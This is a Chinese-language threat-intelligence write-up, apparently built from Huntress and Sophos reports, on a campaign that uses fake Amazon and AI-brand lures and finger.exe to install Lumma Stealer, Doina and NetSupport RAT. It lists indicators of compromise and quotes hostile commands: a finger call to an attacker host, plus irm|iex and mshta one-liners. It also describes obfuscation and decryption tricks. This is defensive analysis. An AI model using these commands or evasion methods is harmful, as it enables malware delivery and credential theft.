# [事件] 仿冒亚马逊登录与 AI 品牌弹窗借 finger 工具绕过监控投递窃密器

* **攻击类型**：ClickFix / InstallFix 剪贴板命令诱导（付费搜索广告 + 仿冒 Amazon 登录/Claude/ChatGPT 品牌诱饵 + 冷门内置网络工具 `finger.exe` 及 `mshta`/`irm` 绕过脚本监控）多阶段投递 Doina、Lumma Stealer 与 NetSupport RAT
* **活跃时间与地区**：2025 年 7 月至 2026 年 10 月（Sophos MDR 统计周期为 2025 年 7 月 2 日至 2026 年 6 月 29 日，于 2026 年 8 月 19 日发布；Huntress 追踪的亚马逊 `finger` 战役于 2026 年 10 月 21 日披露，并指出攻击者滥用 `finger` 开展 ClickFix 攻击已持续至少一年）；波及北美及全球终端用户（已造成至少 3 家 Huntress 客户中招；Huntress《Tragic Quadrant》报告显示 2026 年 ClickFix 占托管 EDR 告警信号的 2.2%，其中近 99% 为高危；Sophos 同期核实 38 起 AI 相关真实威胁中，30 起为 AI 软件仿冒，其中 26 起冒用 Claude 品牌，另有 4 家客户安装假冒 Perplexity 扩展）
* **涉事软件与样本**：
  * **伪装品牌与载体**：Amazon Business 付费搜索广告与仿冒登录页（`sites.google[.]com/view/ch-pc/sign-in`）、AI 工具与品牌（Claude InstallFix 假安装页、ChatGPT 分享链接假中断页、Copilot 文档共享、`AI Sidebar with DeepSeek, ChatGPT, Claude` 及 4.7 星/10,000 安装量假 Perplexity 浏览器扩展）、`IronPython.3.4.2.zip`（伪装 `.pdf` 落地并调用 `\net462\ipyw32.exe`）、便携版 `node.exe`（解压于 `C:\ProgramData\NodeView`）、盗版旧签名 NetSupport Client（`Client32.exe`，8 年前签名，部署于 `C:\ProgramData\Prodclear\`）
  * **恶意家族与组件**：Doina（多用途加载器/RAT）、Lumma Stealer（通过 sRDI 反射型 DLL 注入）、NetSupport RAT、Beagle 后门（假 Claude 站 DLL 侧载链）
  * **钓鱼、广告、载荷与 C2 基础设施**：
    * **亚马逊 `finger` 链（Huntress）**：广告跳板 `orders-amazon[.]com[.]advancedfences[.]com`（含 `aclk`/`gclid`/`gadsource=1`/`gadcampaignid=24300910299`/`gbraid` 参数）；亚马逊仿冒登录页 `sites.google[.]com/view/ch-pc/sign-in`；macOS 备用载荷 `hxxp[://]ashevilleroofingcontractor[.]com/curl/bc9e2dac08fb4f83dddb44f89bf7082bb4134697fbf6a99ad8ce30c634e9fe8a`；`finger` 服务端 `grillrecipespro[.]com`（账户 `DLVBUCeFfF`，端口 `79/tcp`）；载荷与 Doina C2 `grillmasterchef[.]com`（`/90e4a147-1234-505c-a024-062e543b5df8/timer6` 与 `/v6`）；Node.js 包托管 `kiriosyka[.]com/KsxmmKiN5N0j/sqr-viewertr6` 与 `liokida[.]com/KsxmmKiN5N0j/sqr-viewertr6z`；Lumma Stealer C2 `perfectgrillrecipes[.]com`、`thegrilljournal[.]com`、`homelygrill[.]com`、`EmbersAndBites[.]com`；NetSupport C2 `167.148.201[.]106:725`（路径 `/fakeurl.htm`，复用底特律某餐厅合法网站所在 IP）
    * **AI 品牌仿冒链（Sophos）**：假 Claude InstallFix 载荷域名 `download-version[.]1-9-18[.]com`（投递 `claude` / `claude.msixbundle`、`Claude Setup.zip` 含恶意 `libcef.dll`、木马化 `claude.exe`）；被入侵咨询公司站点挂马指向 AI 主题 C2 `code[.]verification-claude-cdn[.]beer`；恶意 Perplexity 扩展劫持域名 `perplexity-ai[.]online`
  * **样本 SHA-256 哈希（Huntress 报告披露）**：
    * `Timer6`（Cyrillic 替换 + Base64 + 19 字节 XOR Python 脚本）：`d864b28c302db9ed10baf8def0fb26bac0b97d27349d22c4e9390d30fce54649`
    * `V6`（RC4 解密后的 Doina 载荷响应体）：`891cc3ca2d29e9b185a8913e93810f48859d2be1f23ddd977a15cdbeed509e0e`
    * `index.js`（Node 运行时及恶意包工件）：`87a047160eb1a9b92e6ede511252dfc624b0f5a7185ac2cec1c7ebde8cdf4eea`
    * `Nodeview.zip`（Node 运行时压缩包）：`035d396b3a329f59d680dc36a0a639eb7fb306bea97e42f5f53293dce817e8b7`
    * 解密后的 Lumma Stealer 载荷（GUID 命名 `.tmp` 文件）：
      * `754224f2-3449-4ac7-8b13-1cb8e6af6408.tmp`：`24a293a662600b2292d9259baebba1c09b41df82a5c9c20f8572625ae759696f`
      * `1572cef1-df62-4594-a3aa-a9db91b9d7db.tmp`：`b8419a676a3d4af04ea98287a2b85052fae5c06e6278ca9d8bfa4b5b396b39a6`
      * `29d37679-4112-4751-8613-15b94b29ad39.tmp`：`42527a4388ef4ade6f4eaf52706f0ab31cb4e9ced3a56a6b15402551f9f01208`
      * `545b93c2-e4f7-4397-b32c-8a3c77538594.tmp`：`408b7fc4f08f2a9044046025f05995e8cbd5c96c39844aaa8a7eb8ee4697ea89`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（付费搜索广告与 AI 品牌仿冒双线诱入）

* **行为序列与强迫交互**：
  1. **亚马逊商务搜索广告入口（Huntress 主案）**：受害者在 Google 搜索 `"amazon business"` 时，点击排名首位的赞助商广告结果（由攻击者控制的误导性子域名 `orders-amazon[.]com[.]advancedfences[.]com` 托管，URL 携带 `gadsource=1`、`gclid` 等广告追踪参数），被重定向至托管在 Google Sites 私有存储空间的仿冒亚马逊登录页 `sites.google[.]com/view/ch-pc/sign-in`，页面要求输入电子邮箱或手机号码并点击继续。
  2. **AI 品牌仿冒与社交工程入口（Sophos 同期案例）**：攻击者通过恶意广告与搜索引擎投毒（SEO Poisoning），将检索 Claude、ChatGPT、Copilot 等 AI 编程与办公工具的用户引流至拼写仿冒域名（如 Claude InstallFix 假安装页、ChatGPT 分享链接伪造的中断页、冒充微软 Copilot 文档共享的 EvilProxy AiTM 钓鱼页），或在普通被入侵咨询公司站点中挂马并指向 AI 主题 C2 域名 `code[.]verification-claude-cdn[.]beer`；另有攻击者在 Chrome 应用商店上架伪装扩展（如 `"AI Sidebar with DeepSeek, ChatGPT, Claude"` 及假冒 Perplexity 扩展）。
* **真实诱骗原话 / 界面文案**：

> **【仿冒亚马逊登录页界面文案（`sites.google[.]com/view/ch-pc/sign-in`，核验自报告原图）】**
> * `"Sign in"`（登录）
> * `"Email or mobile phone number"`（电子邮件或手机号码）
> * `"Continue"`（继续）
> * `"By continuing, you agree to the Conditions of Use and Privacy Notice."` / `"Need help?"`（继续即表示您同意使用条款和隐私声明。 / 需要帮助？）
>
> **【恶意 AI 扩展上架名称（Sophos）】**
> * `"AI Sidebar with DeepSeek, ChatGPT, Claude"`（集成 DeepSeek、ChatGPT、Claude 的 AI 侧边栏）

![阶段 1 实景（报告原图）：托管于 Google Sites 的高仿 Amazon 登录钓鱼页（sites.google.com/view/ch-pc/sign-in）](../assets/report_screenshots/p4_cf/www-huntress-com-52670261af_c004c340.png)

#### 阶段 2：假人机验证弹窗 / InstallFix 指南触发剪贴板劫持

* **行为序列与强迫交互**：
  1. 在仿冒亚马逊页面中输入邮箱或手机号并提交后，页面随即弹出假 CAPTCHA 验证对话框；用户点击 `"I'm not a robot"` 按钮后，网页脚本在后台静默向剪贴板写入一段经过混淆的恶意命令，并弹出 Windows `Run` 运行框分步操作指引。
  2. **跨平台识别**：当检测到访问端浏览器 User-Agent 为 macOS 时，页面改为输出引导在 Mac Terminal 中运行远端 `curl` 脚本的指令（指向 `ashevilleroofingcontractor[.]com/curl/...`）。
  3. **AI 品牌 InstallFix 变体**：不同于经典 ClickFix 假报错或假验证框，Sophos 观测到的 Claude **InstallFix** 站点向受害者呈现制作精良的“分步安装指南”，诱导其直接复制执行 `mshta` 或 `irm <url> | iex` 单行命令，另有多起关联案例沿用同一套 AI 主题基础设施弹出假 CAPTCHA 分发 Lumma Stealer。
* **真实诱骗原话 / 界面文案**：

> **【假 CAPTCHA 触发按钮与变体转述】**
> * `"I'm not a robot"`（我不是机器人 —— 仿冒亚马逊提交后弹出的假验证对话框按钮）
> * **【原文转述话术】**：面向 macOS 用户的分支弹出替代指引，诱导在 Mac Terminal 中运行 `curl` 脚本；Sophos 观测的 Claude InstallFix 页面则以精良“分步安装指南”话术诱导复制运行 `mshta` 或 `irm` 单行命令。

#### 阶段 3：端内强迫交互（空格掩盖命令诱导 Run 框运行冷门 `finger.exe`）

* **行为序列与强迫交互**：
  1. 受害者依弹窗提示打开 Windows `Run` 运行框粘贴并回车。为了防止用户在狭窄的输入框中察觉异常，攻击者在真正的命令行尾部拼接了大量空格与连字符，将前置指令挤出可视边界，使运行框中仅显现引导性提示 `"Push the Enter key."`。
  2. 被执行的实际命令行通过逗号、脱字符 `^`、连字符 `-` 与下划线 `_` 切分关键字绕过命令行特征检测，最终调用 Windows 数十年历史且极少被现代网络策略封禁的内置网络工具 `finger.exe`，通过默认明文端口 `79/tcp` 连接攻击者域名的指定账户：`finger DLVBUCeFfF@grillrecipespro[.]com`。
  3. Sophos 在 MDR 案例中也观测到使用 AI 主题域名诱导受害者在 Windows Run 对话框执行 `finger.exe` 的同类链路，利用传统 EDR 对脚本解释器（PowerShell/`mshta`）监控严密而对冷门原生工具 `finger.exe` 放行的盲区完成初始通信。
* **真实诱骗原话 / 界面文案**：

> **【剪贴板命令尾部在 Run 运行框内呈现的遮蔽文本】**
> * `"Push the Enter key."`（按下回车键。）

#### 阶段 4：`.plan` 隐藏脚本拉取 IronPython 与多阶段隐蔽载荷收割

* **行为序列与强迫交互**：
  1. **`.plan` 空行隐藏与 IronPython 伪装落地**：`grillrecipespro[.]com` 返回的账户 `.plan` 文件顶部刻意填充 **68 个额外换行符（回车）**，将恶意脚本推至普通终端屏幕视口之外；底部脚本调用 `curl` 从 GitHub 官方仓库下载合法 `IronPython.3.4.2.zip` 至用户 `%TEMP%` 目录并**伪装保存为 `.pdf` 扩展名**，随后调用系统内置 `tar` 解压，向 `\net462\ipyw32.exe` 传入 Base64 + zlib 压缩的 Python 载荷，拉取并执行 `hxxp://grillmasterchef[.]com/.../timer6`。
  2. **Cyrillic 替换解码 → Doina 加载器**：`timer6` 解密还原（见下文静态逆向特征）出 PE 加载器并检索本机 `.ini` 配置文件，随后以真实浏览器 UA 下载 `v6` 并以文件头前 64 字节为密钥执行 RC4 解密，内存注入通用远控/分发木马 **Doina**。
  3. **便携式 Node.js 运行时 + AES-GCM 解密注入 Lumma Stealer**：Doina 通过 HTTPS POST 回连 `grillmasterchef[.]com` 后，从 `kiriosyka[.]com` 下载 52 MB 压缩包 `sqr-viewertr6`（含合法便携版 `node.exe` 与高度混淆的 `index.js`）解压至 `C:\ProgramData\NodeView\` 并执行（后续更新可带 `?exclude_bins=true` 仅拉取约 20 MB 更新包，服务端每次随机在包尾追加空字节以致每次下载哈希均唯一，且每日更换 1–2 次）。`index.js` 拉取两个 GUID 命名的无 PE 头高熵 `.tmp` 文件，用 AES-256-GCM 解密后通过小型文件（约 17 KB 的 sRDI 反射型 DLL 注入器）将大型文件（>19 MB 的 **Lumma Stealer**）进程镂空注入内存；Lumma 先通过 HTTPS POST 向 `perfectgrillrecipes[.]com` 注册主机名与用户名，再切换为 WebSocket 协议与 `thegrilljournal[.]com`/`homelygrill[.]com` 保持长连接心跳，按指令窃取 Chrome/Edge/Firefox/Opera 浏览器、Ledger/Electrum/Atomic Wallet 加密钱包、LastPass/Dashlane/1Password/NordPass/RoboForm 密码管理器、邮件客户端及 PowerShell 相关凭证。
  4. **旧签名盗版 NetSupport RMM 同步驻留**：攻击包同时在 `C:\ProgramData\Prodclear\` 释放 8 年前合法签名的盗版 **NetSupport Client**（`Client32.exe`），经非标端口 `725/tcp`（HTTPS）直连 `167.148.201[.]106/fakeurl.htm`（该 IP 正常仅托管底特律某合法餐厅网站），实现双通道持久化远控；而在 Sophos 的假 Claude InstallFix 案例中，还观测到通过 `mshta` 拉取 `claude.msixbundle` 并运行 `irm <url> | iex` 对浏览器进程实施镂空注入，或借 `Claude Setup.zip` 侧载恶意 `libcef.dll` 投递 `Beagle` 后门。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的交互话术。

---

### 真实样本静态逆向与代码对抗特征

* **`finger.exe` 命令行混淆与 `.plan` 隐蔽架构**：
  * 剪贴板命令在 `cmd` 层插入逗号、脱字符 `^`、连字符 `-` 与下划线 `_` 打断 `finger` 命令特征（Windows 命令解释器自动忽略上述分隔字符），并在尾部以空格和 `-` 垫长隐藏真实指令；远程 `.plan` 文件前 68 行为空行，真正执行逻辑利用 `curl` 下载 `IronPython.3.4.2.zip` 为 `.pdf` 后调用 `tar` 解压运行 `ipyw32.exe`。
* **`timer6`（SHA-256: `d864b28c302db9ed10baf8def0fb26bac0b97d27349d22c4e9390d30fce54649`）多层字符替换与 XOR 壳**：
  * 第 1 层为遭破坏的 Base64 文本：攻击者将部分拉丁字母替换为外观相近的西里尔字母（如西里尔小写字母 `"Yo"`），导致标准 Base64 解码器直接报错；运行时脚本先将西里尔字符还原为 ASCII 字母再进行 Base64 解码。
  * 第 2 层为参考开源渗透框架 Veil `shellcode_inject/flat.py` 改造的 Python 注入脚本（沿用 `HeapCreate`、`HeapAlloc` 标志、缓冲区复制及原生 API 调用序列），内嵌独立的 Base64 密钥块，解码为 **19 字节 XOR 密钥**（`84 0d ff da 80 29 b6 1b 52 9b 42 40 5d 55 aa 80 a5 7e 7c`）解密出内存 PE 加载器。
  * PE 加载器随后利用 `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36` 下载 `v6`，取其**前 64 字节作为 RC4 密钥**解密出 Doina 内存执行。
* **便携 Node.js 包与 AES-256-GCM 内存加载机制**：
  * 服务端每次响应 `sqr-viewertr6` 请求时在压缩包末尾随机追加数量不等的空字节（null bytes），使每次抓取获得的文件 SHA-256 均不相同，规避基于哈希的静态黑名单。
  * `index.js` 对下载的两个无 PE 头高熵 `.tmp` 文件（~17 KB sRDI 注入器与 >19 MB Lumma Stealer）采用同一套 **AES-256-GCM** 解密格式：每个文件**前 12 字节为 Nonce，紧随其后的 16 字节为解密密钥**，解密后即通过 sRDI 进程镂空纯内存注入运行。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Amazon-Themed ClickFix Campaign Serves Up Finger-Licking Malware - Huntress](https://www.huntress.com/blog/amazon-clickfix-finger)
  * [Fake AI, real malware: Attackers impersonating AI brands - Sophos](https://www.sophos.com/en-us/blog/fake-ai-real-malware-attackers-impersonating-ai-brands)
